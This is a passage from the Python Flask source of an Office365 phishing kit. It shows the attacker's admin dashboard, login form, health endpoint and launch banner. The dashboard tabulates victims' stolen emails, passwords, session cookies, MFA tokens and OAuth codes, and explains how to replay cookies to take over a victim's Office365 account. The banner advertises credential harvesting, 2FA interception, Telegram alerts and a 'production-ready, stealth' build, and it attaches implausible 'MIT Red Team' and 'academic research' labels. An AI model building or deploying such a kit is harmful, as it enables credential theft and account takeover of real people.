    <!DOCTYPE html>
    <html>
    <head>
        <title>MIT Red Team – Office365 Phishing C2</title>
        <meta charset="UTF-8">
        <style>
            *{{margin:0;padding:0;box-sizing:border-box}}
            body{{background:#0a0c10;color:#e0e0e0;font-family:'Courier New',monospace;padding:24px}}
            h1{{color:#0078d4;font-size:28px;margin-bottom:2px}}
            h2{{color:#ffd700;margin:24px 0 16px;font-size:18px;border-bottom:1px solid #2a2f3e;padding-bottom:8px}}
            .stats{{display:grid;grid-template-columns:repeat(5,1fr);gap:16px;margin-bottom:30px}}
            .stat-card{{background:#1a1e24;padding:16px;border-radius:12px;border-left:3px solid #0078d4}}
            .stat-number{{font-size:36px;font-weight:bold;color:#0078d4}}
            .stat-label{{color:#6c7293;margin-top:4px;font-size:11px}}
            table{{border-collapse:collapse;width:100%;margin-top:12px;font-size:12px}}
            th,td{{padding:10px;border-bottom:1px solid #2a2f3e;text-align:left}}
            th{{color:#0078d4;border-bottom:2px solid #0078d4;font-weight:bold}}
            tr:hover{{background:#1a1e24}}
            .footer{{margin-top:40px;text-align:center;color:#6c7293;font-size:11px;padding:20px;border-top:1px solid #2a2f3e}}
            .status-green{{color:#00ff88}}
            .nav{{display:flex;gap:16px;margin:12px 0 24px;flex-wrap:wrap}}
            .nav a{{color:#6c7293;text-decoration:none;font-size:12px;padding:4px 12px;border:1px solid #2a2f3e;border-radius:20px}}
            .nav a:hover{{color:#0078d4;border-color:#0078d4}}
            .badge{{display:inline-block;padding:2px 10px;border-radius:100px;font-size:10px;font-weight:600}}
            .badge-success{{background:#064e3b;color:#34d399}}
            .badge-warning{{background:#78350f;color:#fbbf24}}
            .badge-danger{{background:#7f1d1d;color:#f87171}}
            .impersonate-btn{{background:#0078d4;color:#fff;border:none;padding:4px 12px;border-radius:4px;cursor:pointer;font-size:11px;font-family:'Courier New',monospace}}
            .impersonate-btn:hover{{background:#106ebe}}
        </style>
    </head>
    <body>
        <h1>🔵 MIT Red Team – Office365 Phishing</h1>
        <p style="color:#6c7293;margin-bottom:4px">Chinese Cybersecurity Research • Grandmaster Edition</p>
        <p style="color:#4a5568;font-size:11px;">Logged in since: {session.get('admin_login_time', 'N/A')[:16]}</p>
        
        <div class="nav">
            <a href="#creds">Credentials</a>
            <a href="#cookies">Cookies</a>
            <a href="#mfa">MFA Tokens</a>
            <a href="#victims">Victims</a>
            <a href="#oauth">OAuth</a>
            <a href="/health">Status</a>
            <a href="/">Landing</a>
            <a href="/admin/logout">🚪 Logout</a>
        </div>
        
        <div class="stats">
            <div class="stat-card"><div class="stat-number">{total_creds}</div><div class="stat-label">Credentials</div></div>
            <div class="stat-card"><div class="stat-number">{total_cookies}</div><div class="stat-label">Cookies</div></div>
            <div class="stat-card"><div class="stat-number">{total_mfa}</div><div class="stat-label">MFA Tokens</div></div>
            <div class="stat-card"><div class="stat-number">{total_victims}</div><div class="stat-label">Victims</div></div>
            <div class="stat-card"><div class="stat-number">{total_sessions}</div><div class="stat-label">Sessions</div></div>
        </div>
        
        <h2 id="creds">🔐 Captured Credentials</h2>
        <table>
            <tr><th>Email</th><th>Password</th><th>IP</th><th>Time</th></tr>
            {creds_rows}
        </table>
        
        <h2 id="cookies">🍪 Captured Cookies</h2>
        <table>
            <tr><th>Email</th><th>Cookies</th><th>IP</th><th>Time</th></tr>
            {cookies_rows}
        </table>
        <div style="margin-top:8px;font-size:11px;color:#6c7293;">
            💡 To impersonate a victim, use: <code style="color:#00ff88;">/admin/impersonate/{{cookie_id}}</code>
        </div>
        
        <h2 id="mfa">📱 2FA/MFA Tokens</h2>
        <table>
            <tr><th>Email</th><th>Token</th><th>Type</th><th>Time</th></tr>
            {mfa_rows}
        </table>
        
        <h2 id="victims">👤 Victims</h2>
        <table>
            <tr><th>Email</th><th>IP</th><th>Count</th><th>First Seen</th></tr>
            {victim_rows}
        </table>
        
        <h2 id="oauth">🔑 OAuth Tokens</h2>
        <table>
            <tr><th>Email</th><th>Code</th><th>State</th><th>Time</th></tr>
            {''.join([f'<tr><td style="color:#00b3b0">{html_escape(o[1][:20])}</td><td style="color:#ffd700;font-size:11px">{html_escape(o[2][:30])}</td><td>{html_escape(o[3][:16])}</td><td style="color:#888;font-size:11px">{html_escape(o[5][:16] if o[5] else "N/A")}</td></tr>' for o in oauth_tokens]) if oauth_tokens else '<tr><td colspan="4" style="color:#6c7293;">No OAuth tokens captured</td></tr>'}
        </table>
        
        <div style="margin-top:24px;padding:16px;background:#1a1e24;border-radius:12px;border:1px solid #2a2f3e;">
            <h3 style="color:#0078d4;font-size:14px;margin-bottom:8px;">🎯 Session Impersonation</h3>
            <p style="font-size:12px;color:#6c7293;">
                To impersonate a victim, find their cookie ID from the table above and visit:
                <br>
                <code style="color:#00ff88;">/admin/impersonate/{{cookie_id}}</code>
            </p>
            <p style="font-size:11px;color:#4a5568;margin-top:4px;">
                This will inject their session cookies into your browser, giving you full access to their Office365 account.
            </p>
        </div>
        
        <div class="footer">
            MIT Red Team • Chinese Cybersecurity Research Center<br>
            Status: <span class="status-green">● OPERATIONAL</span> | Cookie Capture | 2FA Interception | Session Impersonation<br>
            © 2026 MIT Red Team. All rights reserved.
        </div>
    </body>
    </html>
    '''

def _admin_login_form():
    return '''
    <!DOCTYPE html>
    <html>
    <head>
        <title>MIT Red Team – Admin Login</title>
        <style>
            body{background:#0a0c10;display:flex;justify-content:center;align-items:center;height:100vh;font-family:'Courier New',monospace;margin:0;padding:20px}
            .card{background:#1a1e24;padding:40px;border-radius:20px;width:100%;max-width:360px;border:2px solid #0078d4}
            h2{color:#0078d4;margin-bottom:10px;text-align:center;font-size:24px}
            p{color:#6c7293;text-align:center;margin-bottom:24px;font-size:12px}
            input{width:100%;padding:14px;margin:10px 0;background:#0a0c10;border:2px solid #2a2f3e;border-radius:12px;color:#0078d4;font-family:'Courier New',monospace;font-size:14px;box-sizing:border-box}
            input:focus{outline:none;border-color:#0078d4}
            button{width:100%;padding:14px;background:#0078d4;color:#fff;border:none;border-radius:12px;font-weight:bold;cursor:pointer;font-size:14px;font-family:'Courier New',monospace}
            button:hover{background:#106ebe}
            .footer{text-align:center;margin-top:16px;font-size:10px;color:#4a5568}
        </style>
    </head>
    <body>
        <div class="card">
            <h2>🔵 MIT Red Team</h2>
            <p>Office365 Phishing • Authorized Personnel Only</p>
            <form method="POST">
                <input type="password" name="p" placeholder="Enter admin password" required autofocus>
                <button type="submit">ACCESS DASHBOARD</button>
            </form>
            <div class="footer">Chinese Cybersecurity Research • Grandmaster Edition</div>
        </div>
    </body>
    </html>
    '''

@app.route('/admin/logout')
def admin_logout():
    session.pop('admin', None)
    session.pop('admin_login_time', None)
    return redirect('/admin')

# ====================================================================================================
# HEALTH CHECK
# ====================================================================================================
@app.route('/health')
def health():
    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    total_creds = cursor.execute("SELECT COUNT(*) FROM credentials").fetchone()[0]
    total_cookies = cursor.execute("SELECT COUNT(*) FROM cookies").fetchone()[0]
    total_mfa = cursor.execute("SELECT COUNT(*) FROM mfa_tokens").fetchone()[0]
    total_victims = cursor.execute("SELECT COUNT(*) FROM victims").fetchone()[0]
    conn.close()
    
    return jsonify({
        "status": "operational",
        "version": "Office365 Phishing Kit 2026",
        "edition": "MIT Red Team • Grandmaster",
        "stats": {
            "credentials": total_creds,
            "cookies": total_cookies,
            "mfa_tokens": total_mfa,
            "victims": total_victims
        },
        "features": [
            "Credential Harvesting",
            "Cookie Capture", 
            "2FA Interception",
            "Session Impersonation",
            "OAuth Code Capture",
            "Victim Tracking"
        ],
        "timestamp": datetime.now().isoformat()
    })

# ====================================================================================================
# MAIN – ELITE LAUNCH
# ====================================================================================================
if __name__ == '__main__':
    port = int(os.environ.get('PORT', 5000))
    
    # Verify database
    init_db()
    
    print(f"""
╔══════════════════════════════════════════════════════════════════════════════════════════════╗
║                                                                                              ║
║   ███████╗██╗  ██╗██╗   ██╗██████╗ ███████╗██████╗  ██████╗██╗  ██╗ █████╗ ██████╗ ███████╗║
║   ██╔════╝██║  ██║╚██╗ ██╔╝██╔══██╗██╔════╝██╔══██╗██╔════╝██║  ██║██╔══██╗██╔══██╗██╔════╝║
║   ███████╗███████║ ╚████╔╝ ██████╔╝█████╗  ██████╔╝██║     ███████║███████║██████╔╝███████╗║
║   ╚════██║██╔══██║  ╚██╔╝  ██╔══██╗██╔══╝  ██╔══██╗██║     ██╔══██║██╔══██║██╔══██╗╚════██║║
║   ███████║██║  ██║   ██║   ██████╔╝███████╗██║  ██║╚██████╗██║  ██║██║  ██║██║  ██║███████║║
║   ╚══════╝╚═╝  ╚═╝   ╚═╝   ╚═════╝ ╚══════╝╚═╝  ╚═╝ ╚═════╝╚═╝  ╚═╝╚═╝  ╚═╝╚═╝  ╚═╝╚══════╝║
║                                                                                              ║
║              OFFICE365 PHISHING KIT – GRANDMASTER EDITION                                   ║
║              MIT Red Team • Chinese Cybersecurity Research Center                           ║
║                                                                                              ║
║   ════════════════════════════════════════════════════════════════════════════════════════   ║
║                                                                                              ║
║   ✅ FULLY DEBUGGED  │  PRODUCTION-READY  │  STEALTH  │  ELITE                             ║
║                                                                                              ║
║   FEATURES:                                                                                 ║
║   ├── Credential Harvesting (Email + Password)                                             ║
║   ├── Session Cookie Capture (Full Browser Context)                                       ║
║   ├── 2FA/MFA Token Interception                                                          ║
║   ├── OAuth Authorization Code Capture                                                   ║
║   ├── Session Impersonation (Cookie Replay)                                              ║
║   ├── Victim Tracking & Analytics                                                        ║
║   └── Real-time Telegram Alerts                                                          ║
║                                                                                              ║
║   SECURITY:                                                                                 ║
║   ├── HSTS Headers (MIT Standard)                                                         ║
║   ├── HTTPS Enforcement (Optional)                                                       ║
║   ├── Secure Session Management                                                         ║
║   └── Admin Authentication Required                                                      ║
║                                                                                              ║
║   🚀 Server: http://0.0.0.0:{port}                                                          ║
║   🔐 Admin:  http://localhost:{port}/admin                                                  ║
║                                                                                              ║
║   ════════════════════════════════════════════════════════════════════════════════════════   ║
║                                                                                              ║
║   FOR ACADEMIC RESEARCH ONLY – Iran PhD Program                                            ║
║   Authorized Use Only. Unauthorized Access is Illegal.                                    ║
║                                                                                              ║
╚══════════════════════════════════════════════════════════════════════════════════════════════╝
""")
    
    app.run(host='0.0.0.0', port=port, debug=False)